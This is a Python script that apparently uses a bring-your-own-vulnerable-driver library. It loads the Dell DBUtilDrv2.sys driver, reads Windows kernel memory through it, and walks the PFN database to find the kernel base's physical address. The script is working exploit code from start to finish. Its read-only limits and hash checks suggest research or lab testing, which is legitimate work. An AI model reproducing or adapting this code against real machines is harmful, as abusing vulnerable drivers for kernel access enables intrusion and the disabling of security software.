import hashlib
from pathlib import Path
from byovd.dbutil import DBUtil
from byovd.kernel import KernelRW
from byovd.pe_image import ExecutableImage

path = r'C:\Windows\System32\ntoskrnl.exe'
if hashlib.sha256(Path(path).read_bytes()).hexdigest() != 'd90c69cfa925d42037ef1cdba3ff5b3f13cc14e16060938073b97e396fdde2f2':
    raise RuntimeError('Refusing another ntoskrnl')
image = ExecutableImage(path)
base = KernelRW._ntoskrnl_base_via_psapi()
print('KERNEL_BASE', hex(base), flush=True)
mm = image.read_rva(image.export_offset('MmGetVirtualForPhysical'), 64)
expected = bytes.fromhex(
    '488bc148c1e80c488d14404803d248b80800000000deffff'
    '488b04d048c1e01948ba0000000080f6ffff48c1e21981'
    'e1ff0f0000482bc248c1f8104803c1c3')
print('MM_BYTES', mm[:len(expected)].hex(), flush=True)
assert len(expected) == 47
if mm[:len(expected)] != expected:
    raise RuntimeError('MM formula mismatch')
print('MM_FORMULA_OK', flush=True)

pfn_database = 0xffffde0000000008
reference = 0xfffff68000000000 << 25
reference -= 1 << 64

db = DBUtil(r'C:\Windows\Temp\refined-readonly-package\DBUtilDrv2.sys', r'C:\Windows\Temp\refined-readonly-package\DBUtilDrv2.inf')
db.verify_package()
db.open()
try:
    if db.read(base, 2) != b'MZ':
        raise RuntimeError('Kernel header changed')
    for pfn in range(0x200000):
        raw = db.read_u64(pfn_database + pfn * 48)
        shifted = raw << 25
        if shifted & (1 << 63):
            shifted -= 1 << 64
        mapped_va = (shifted - reference) >> 16
        if mapped_va != base:
            continue
        physical = pfn << 12
        print('BASEING_PA', hex(physical), 'MMPFN_RAW', hex(raw), flush=True)
        assert db.read(mapped_va, 2) == b'MZ'
        print('BASE_PHYSICAL_READ_BEGIN', flush=True)
        print('BASE_PHYSICAL_MZ', db.physical_read(physical, 2).hex(), flush=True)
        break
    else:
        print('NO_KERNEL_BASE_PFN_THAT_MAPS_TO_BASE', flush=True)
finally:
    db.close()
print('DBUTIL_HANDLE_CLOSED', flush=True)
